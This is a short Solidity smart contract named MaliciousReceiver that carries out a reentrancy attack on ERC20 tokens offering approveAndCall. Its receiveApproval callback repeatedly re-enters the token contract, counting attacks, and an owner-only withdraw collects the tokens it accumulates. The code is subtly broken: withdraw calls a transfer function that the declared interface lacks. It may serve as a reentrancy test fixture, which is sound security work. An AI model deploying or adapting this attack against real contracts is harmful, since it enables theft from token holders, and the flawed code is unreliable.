pragma solidity ^0.8.0;

interface IERC20 {
    function transferFrom(address from, address to, uint tokens) external returns (bool success);
    function approve(address spender, uint tokens) external returns (bool success);
    function balanceOf(address tokenOwner) external view returns (uint balance);
}

interface IApproveAndCallFallBack {
    function receiveApproval(address from, uint256 tokens, address token, bytes memory data) external;
}

contract MaliciousReceiver is IApproveAndCallFallBack {
    IERC20 public token;
    address public owner;
    uint public attackCount;
    uint public constant MAX_ATTACKS = 3;

    constructor(address _token) {
        token = IERC20(_token);
        owner = msg.sender;
    }

    function receiveApproval(address from, uint256 tokens, address tokenAddr, bytes memory data) external override {
        require(msg.sender == address(token), "Only token contract");
        attackCount++;
        
        if (attackCount < MAX_ATTACKS) {
            // Reenter by approving and calling again
            token.approve(address(this), tokens);
            (bool success, ) = address(token).call(
                abi.encodeWithSignature("approveAndCall(address,uint256,bytes)", address(this), tokens, data)
            );
            require(success, "Reentrancy failed");
        }
    }

    function withdraw() external {
        require(msg.sender == owner, "Only owner");
        token.transfer(owner, token.balanceOf(address(this)));
    }
}
